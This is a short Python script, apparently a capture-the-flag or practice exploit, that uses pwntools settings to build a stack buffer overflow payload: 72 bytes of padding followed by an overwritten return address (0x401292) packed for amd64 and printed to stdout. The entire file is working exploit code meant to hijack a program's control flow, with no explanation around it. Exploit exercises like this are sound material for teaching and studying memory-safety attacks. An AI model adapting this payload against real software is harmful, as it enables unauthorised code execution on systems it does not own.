import struct
import sys

from pwn import context

context.arch = "amd64"
context.os = "linux"

ADDR   = 0x0000000000401292
OFFSET = 72

payload = b"A" * OFFSET
payload += struct.pack("<Q", ADDR)

sys.stdout.buffer.write(payload)
